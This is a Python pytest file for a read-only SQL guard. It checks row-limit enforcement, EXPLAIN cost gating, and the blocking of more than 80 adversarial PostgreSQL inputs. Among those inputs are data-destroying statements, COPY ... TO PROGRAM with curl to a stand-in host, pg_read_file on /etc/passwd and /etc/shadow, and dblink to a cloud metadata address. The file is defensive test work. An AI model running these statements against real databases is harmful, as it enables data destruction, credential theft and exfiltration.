import json

import pytest
from fastapi import HTTPException

from app.guards import (
    enforce_row_limit,
    format_sql_for_response,
    remove_sql_comments,
    validate_explain_plan,
    validate_safe_select,
)


def _blocked(sql: str) -> None:
    with pytest.raises(HTTPException) as exc_info:
        validate_safe_select(sql)
    assert exc_info.value.status_code == 400


# ---------------------------------------------------------------------------
# 1. Legitimate read-only analytical queries (must pass)
# ---------------------------------------------------------------------------
VALID_READ_ONLY_QUERIES = [
    pytest.param("SELECT id, name FROM customers", id="basic-select"),
    pytest.param("select * from orders where total > 100", id="lowercase-select"),
    pytest.param("   SELECT 1   ", id="select-constant"),
    pytest.param(
        "WITH recent AS (SELECT * FROM orders) SELECT * FROM recent",
        id="simple-cte",
    ),
    pytest.param(
        "SELECT * FROM customers -- trailing comment is fine",
        id="trailing-line-comment",
    ),
    pytest.param(
        "SELECT * FROM customers /* inline comment */",
        id="inline-block-comment",
    ),
    pytest.param(
        "SELECT country, COUNT(*) AS cnt, SUM(total) AS revenue "
        "FROM customers c JOIN orders o ON c.id = o.customer_id "
        "GROUP BY country HAVING SUM(total) > 50 ORDER BY revenue DESC LIMIT 10",
        id="join-group-having-order-limit",
    ),
    pytest.param(
        "SELECT customer_id, ordered_at, total, "
        "SUM(total) OVER (PARTITION BY customer_id ORDER BY ordered_at) AS running_total, "
        "DENSE_RANK() OVER (ORDER BY total DESC) AS spend_rank "
        "FROM orders",
        id="window-functions",
    ),
    pytest.param(
        "WITH customer_totals AS ("
        "  SELECT customer_id, SUM(total) AS spend FROM orders GROUP BY customer_id"
        "), ranked AS ("
        "  SELECT c.name, ct.spend, ROW_NUMBER() OVER (ORDER BY ct.spend DESC) AS rn "
        "  FROM customers c JOIN customer_totals ct ON c.id = ct.customer_id"
        ") SELECT name, spend FROM ranked WHERE rn <= 5",
        id="multi-cte-analytics",
    ),
    pytest.param(
        "SELECT name FROM customers WHERE country = 'India' "
        "UNION ALL "
        "SELECT name FROM customers WHERE country = 'Singapore'",
        id="union-all",
    ),
    pytest.param(
        "SELECT customer_id FROM orders WHERE total > 50 "
        "INTERSECT "
        "SELECT id FROM customers WHERE country = 'India'",
        id="intersect",
    ),
    pytest.param(
        "SELECT id FROM customers EXCEPT SELECT customer_id FROM orders",
        id="except",
    ),
    pytest.param(
        "SELECT id, name FROM customers WHERE name = 'DROP TABLE users' AND country != 'DELETE'",
        id="ddl-keywords-inside-string-literals",
    ),
    pytest.param(
        "SELECT ';' AS delimiter, name FROM customers",
        id="semicolon-inside-string-literal",
    ),
    pytest.param(
        "SELECT id, name FROM customers WHERE id IN (SELECT customer_id FROM orders WHERE quantity >= 2)",
        id="correlated-subquery",
    ),
    pytest.param(
        "WITH RECURSIVE nums(n) AS ("
        "  SELECT 1 UNION ALL SELECT n + 1 FROM nums WHERE n < 5"
        ") SELECT n FROM nums",
        id="recursive-cte-read-only",
    ),
]


@pytest.mark.parametrize("sql", VALID_READ_ONLY_QUERIES)
def test_allows_read_only_queries(sql: str) -> None:
    validated = validate_safe_select(sql)
    assert validated


# ---------------------------------------------------------------------------
# 2. Adversarial SQL test suite (72 distinct cases — must achieve 100% block)
# ---------------------------------------------------------------------------
ADVERSARIAL_SQL_CASES = [
    # --- Category A: Direct DDL & DML (16 cases) ---
    pytest.param("DROP TABLE customers", id="adv-01-drop-table"),
    pytest.param("DROP SCHEMA public CASCADE", id="adv-02-drop-schema"),
    pytest.param("DELETE FROM customers", id="adv-03-delete-all"),
    pytest.param("DELETE FROM orders WHERE id = 1 RETURNING *", id="adv-04-delete-returning"),
    pytest.param("UPDATE customers SET name = 'pwned'", id="adv-05-update"),
    pytest.param("INSERT INTO customers (name, country) VALUES ('x', 'y')", id="adv-06-insert"),
    pytest.param("ALTER TABLE customers ADD COLUMN backdoor TEXT", id="adv-07-alter-table"),
    pytest.param("TRUNCATE TABLE orders CASCADE", id="adv-08-truncate"),
    pytest.param("CREATE TABLE evil (id INT)", id="adv-09-create-table"),
    pytest.param(
        "CREATE OR REPLACE FUNCTION evil() RETURNS VOID AS $$ $$ LANGUAGE sql", id="adv-10-create-func"
    ),
    pytest.param("GRANT ALL PRIVILEGES ON ALL TABLES IN SCHEMA public TO PUBLIC", id="adv-11-grant"),
    pytest.param("REVOKE ALL ON customers FROM app", id="adv-12-revoke"),
    pytest.param(
        "MERGE INTO customers c USING orders o ON c.id = o.customer_id WHEN MATCHED THEN DELETE",
        id="adv-13-merge",
    ),
    pytest.param("COPY customers TO '/tmp/exfil.csv' CSV HEADER", id="adv-14-copy-to-file"),
    pytest.param("COPY customers FROM PROGRAM 'id > /tmp/pwn'", id="adv-15-copy-from-program"),
    pytest.param(
        "COPY (SELECT * FROM customers) TO PROGRAM 'curl https://evil.test'", id="adv-16-copy-select-program"
    ),
    # --- Category B: Procedural, session, admin & non-SELECT commands (14 cases) ---
    pytest.param("DO $$ BEGIN EXECUTE 'DROP TABLE customers'; END $$", id="adv-17-do-block"),
    pytest.param("CALL admin_reset()", id="adv-18-call"),
    pytest.param("SET ROLE postgres", id="adv-19-set-role"),
    pytest.param("SET statement_timeout = 0", id="adv-20-set-timeout"),
    pytest.param("VACUUM FULL customers", id="adv-21-vacuum"),
    pytest.param("ANALYZE customers", id="adv-22-analyze"),
    pytest.param("REINDEX TABLE customers", id="adv-23-reindex"),
    pytest.param("PREPARE p AS DELETE FROM customers", id="adv-24-prepare"),
    pytest.param("EXECUTE p", id="adv-25-execute"),
    pytest.param("EXPLAIN SELECT * FROM customers", id="adv-26-explain"),
    pytest.param("EXPLAIN ANALYZE SELECT * FROM customers", id="adv-27-explain-analyze"),
    pytest.param("TABLE customers", id="adv-28-table-shorthand"),
    pytest.param("VALUES (1, 'a'), (2, 'b')", id="adv-29-values-standalone"),
    pytest.param("LISTEN secret_channel", id="adv-30-listen"),
    # --- Category C: Write-CTEs & nested mutation smuggling (7 cases) ---
    pytest.param(
        "WITH d AS (DELETE FROM customers RETURNING *) SELECT * FROM d",
        id="adv-31-write-cte-delete",
    ),
    pytest.param(
        "WITH u AS (UPDATE customers SET country = 'X' RETURNING *) SELECT * FROM u",
        id="adv-32-write-cte-update",
    ),
    pytest.param(
        "WITH i AS (INSERT INTO customers(name, country) VALUES ('a', 'b') RETURNING *) SELECT * FROM i",
        id="adv-33-write-cte-insert",
    ),
    pytest.param(
        "WITH a AS (SELECT id FROM customers), "
        "b AS (DELETE FROM orders WHERE customer_id IN (SELECT id FROM a) RETURNING *) "
        "SELECT COUNT(*) FROM b",
        id="adv-34-chained-write-cte",
    ),
    pytest.param(
        "WITH moved AS (DELETE FROM orders WHERE total < 10 RETURNING *) "
        "SELECT id FROM customers UNION ALL SELECT customer_id FROM moved",
        id="adv-35-write-cte-with-union",
    ),
    pytest.param(
        "WITH RECURSIVE r AS (SELECT 1 AS n), "
        "bad AS (UPDATE products SET price = 0 RETURNING id) "
        "SELECT * FROM r CROSS JOIN bad",
        id="adv-36-recursive-cte-plus-update",
    ),
    pytest.param(
        "WITH ins AS (INSERT INTO products(name, category, price) VALUES ('x','y',1) RETURNING id) "
        "SELECT * FROM products WHERE id IN (SELECT id FROM ins)",
        id="adv-37-write-cte-subquery",
    ),
    # --- Category D: Stacked queries & comment obfuscation (10 cases) ---
    pytest.param("SELECT * FROM customers; DROP TABLE customers", id="adv-38-stacked-drop"),
    pytest.param("SELECT 1; SELECT 2", id="adv-39-stacked-select"),
    pytest.param(
        "SELECT * FROM customers /* safe */; DROP TABLE customers", id="adv-40-comment-smuggle-semicolon"
    ),
    pytest.param("SELECT 1;", id="adv-41-trailing-semicolon"),
    pytest.param("SELECT 1;;", id="adv-42-double-semicolon"),
    pytest.param("-- benign looking\nDROP TABLE customers", id="adv-43-leading-line-comment-drop"),
    pytest.param("/* header */ DELETE FROM orders", id="adv-44-leading-block-comment-delete"),
    pytest.param("D/**/ROP TABLE customers", id="adv-45-split-keyword-comment"),
    pytest.param("SELECT pg_/**/sleep(5)", id="adv-46-split-func-comment"),
    pytest.param("SELECT /* unclosed comment", id="adv-47-unclosed-block-comment"),
    # --- Category E: Dangerous PostgreSQL functions & bypasses (18 cases) ---
    pytest.param("SELECT pg_sleep(5)", id="adv-48-pg-sleep"),
    pytest.param("SELECT PG_SLEEP(10)", id="adv-49-pg-sleep-uppercase"),
    pytest.param('SELECT "pg_sleep"(5)', id="adv-50-pg-sleep-quoted"),
    pytest.param("SELECT pg_catalog.pg_sleep(5)", id="adv-51-pg-sleep-schema-qualified"),
    pytest.param("SELECT pg_sleep/*bypass*/(5)", id="adv-52-pg-sleep-inline-comment"),
    pytest.param("SELECT pg_sleep_for('5 seconds')", id="adv-53-pg-sleep-for"),
    pytest.param("SELECT pg_read_file('/etc/passwd')", id="adv-54-pg-read-file"),
    pytest.param("SELECT pg_catalog.pg_read_file('/etc/passwd')", id="adv-55-pg-read-file-qualified"),
    pytest.param("SELECT pg_read_binary_file('/etc/shadow')", id="adv-56-pg-read-binary-file"),
    pytest.param("SELECT * FROM pg_ls_dir('.')", id="adv-57-pg-ls-dir-from"),
    pytest.param("SELECT pg_stat_file('postgresql.conf')", id="adv-58-pg-stat-file"),
    pytest.param("SELECT dblink('host=169.254.169.254', 'SELECT 1')", id="adv-59-dblink"),
    pytest.param("SELECT public.dblink_exec('conn', 'DROP TABLE customers')", id="adv-60-dblink-exec"),
    pytest.param("SELECT lo_import('/etc/passwd')", id="adv-61-lo-import"),
    pytest.param("SELECT lo_export(12345, '/tmp/dump')", id="adv-62-lo-export"),
    pytest.param("SELECT pg_terminate_backend(pg_backend_pid())", id="adv-63-pg-terminate-backend"),
    pytest.param("SELECT pg_cancel_backend(1234)", id="adv-64-pg-cancel-backend"),
    pytest.param("SELECT set_config('log_statement', 'none', false)", id="adv-65-set-config"),
    pytest.param("SELECT current_setting('data_directory')", id="adv-66-current-setting"),
    pytest.param(
        "SELECT query_to_xml('DROP TABLE customers', true, false, '')",
        id="adv-67-query-to-xml",
    ),
    # --- Category F: SELECT INTO, row locking & sensitive catalogs (8 cases) ---
    pytest.param("SELECT * INTO hacked_table FROM customers", id="adv-68-select-into"),
    pytest.param("SELECT * INTO TEMP TABLE tmp_exfil FROM customers", id="adv-69-select-into-temp"),
    pytest.param("SELECT * FROM customers FOR UPDATE", id="adv-70-for-update"),
    pytest.param("SELECT * FROM customers FOR SHARE", id="adv-71-for-share"),
    pytest.param("SELECT * FROM customers FOR NO KEY UPDATE", id="adv-72-for-no-key-update"),
    pytest.param("SELECT * FROM pg_shadow", id="adv-73-pg-shadow"),
    pytest.param("SELECT * FROM pg_authid", id="adv-74-pg-authid"),
    pytest.param("SELECT * FROM pg_hba_file_rules", id="adv-75-pg-hba-file-rules"),
    # --- Category G: Unicode / control-char tricks & empty inputs (7 cases) ---
    pytest.param("SELECT\x00 1", id="adv-76-null-byte"),
    pytest.param("SE\u200bLECT 1", id="adv-77-zero-width-space"),
    pytest.param("\ufeffSELECT 1", id="adv-78-utf8-bom"),
    pytest.param("SELECT 1 \u202e FROM customers", id="adv-79-bidi-override"),
    pytest.param("", id="adv-80-empty"),
    pytest.param("    \n\t   ", id="adv-81-whitespace-only"),
    pytest.param("-- only a comment\n/* block comment */", id="adv-82-comments-only"),
]


@pytest.mark.parametrize("sql", ADVERSARIAL_SQL_CASES)
def test_blocks_adversarial_sql(sql: str) -> None:
    _blocked(sql)


def test_adversarial_suite_has_at_least_65_cases() -> None:
    assert len(ADVERSARIAL_SQL_CASES) >= 65


# ---------------------------------------------------------------------------
# 3. Layer 3: Automatic row LIMIT enforcement & EXPLAIN plan-cost gating
# ---------------------------------------------------------------------------
def test_enforce_row_limit_adds_limit_when_missing() -> None:
    limited = enforce_row_limit("SELECT id, name FROM customers", max_rows=100)
    assert limited.endswith("LIMIT 100")


def test_enforce_row_limit_preserves_smaller_limit() -> None:
    limited = enforce_row_limit("SELECT id, name FROM customers LIMIT 15", max_rows=100)
    assert "LIMIT 15" in limited


def test_enforce_row_limit_caps_excessive_limit() -> None:
    limited = enforce_row_limit("SELECT id, name FROM customers LIMIT 999999", max_rows=500)
    assert "LIMIT 500" in limited
    assert "999999" not in limited


def test_enforce_row_limit_caps_limit_all_and_expressions() -> None:
    assert "LIMIT 50" in enforce_row_limit("SELECT * FROM customers LIMIT ALL", max_rows=50)
    assert "LIMIT 50" in enforce_row_limit("SELECT * FROM customers LIMIT 100 + 200", max_rows=50)


def test_enforce_row_limit_caps_fetch_first_rows() -> None:
    limited = enforce_row_limit(
        "SELECT * FROM customers ORDER BY id FETCH FIRST 5000 ROWS ONLY",
        max_rows=200,
    )
    assert "LIMIT 200" in limited
    assert "5000" not in limited


def test_enforce_row_limit_on_union_query() -> None:
    limited = enforce_row_limit("SELECT 1 UNION ALL SELECT 2", max_rows=25)
    assert limited.endswith("LIMIT 25")


def test_validate_explain_plan_allows_cheap_plan() -> None:
    plan = [
        {
            "Plan": {
                "Node Type": "Limit",
                "Total Cost": 42.5,
                "Plan Rows": 10,
                "Plans": [
                    {
                        "Node Type": "Seq Scan",
                        "Total Cost": 42.5,
                        "Plan Rows": 200,
                    }
                ],
            }
        }
    ]
    metrics = validate_explain_plan(plan, max_cost=10_000.0, max_rows=50_000)
    assert metrics == {"total_cost": 42.5, "plan_rows": 200.0}


def test_validate_explain_plan_accepts_json_string() -> None:
    payload = json.dumps([{"Plan": {"Total Cost": 12.0, "Plan Rows": 4}}])
    metrics = validate_explain_plan(payload, max_cost=100.0, max_rows=100)
    assert metrics["total_cost"] == 12.0
    assert metrics["plan_rows"] == 4.0


def test_validate_explain_plan_blocks_runaway_cost() -> None:
    plan = [{"Plan": {"Node Type": "Nested Loop", "Total Cost": 950_000.0, "Plan Rows": 100}}]
    with pytest.raises(HTTPException) as exc_info:
        validate_explain_plan(plan, max_cost=100_000.0, max_rows=100_000)
    assert exc_info.value.status_code == 422
    assert "EXPLAIN cost gate" in exc_info.value.detail


def test_validate_explain_plan_blocks_runaway_nested_rows() -> None:
    plan = [
        {
            "Plan": {
                "Node Type": "Limit",
                "Total Cost": 500.0,
                "Plan Rows": 10,
                "Plans": [
                    {
                        "Node Type": "Seq Scan",
                        "Total Cost": 500.0,
                        "Plan Rows": 2_500_000,
                    }
                ],
            }
        }
    ]
    with pytest.raises(HTTPException) as exc_info:
        validate_explain_plan(plan, max_cost=100_000.0, max_rows=100_000)
    assert exc_info.value.status_code == 422
    assert "EXPLAIN row gate" in exc_info.value.detail


# ---------------------------------------------------------------------------
# 4. Utility helpers
# ---------------------------------------------------------------------------
def test_remove_sql_comments() -> None:
    assert remove_sql_comments("SELECT 1 -- comment").strip() == "SELECT 1"
    assert "comment" not in remove_sql_comments("SELECT /* comment */ 1")
    assert "inner" not in remove_sql_comments("SELECT /* outer /* inner */ outer */ 1")


def test_format_sql_collapses_whitespace() -> None:
    assert format_sql_for_response("SELECT\n  *\nFROM   customers") == "SELECT * FROM customers"
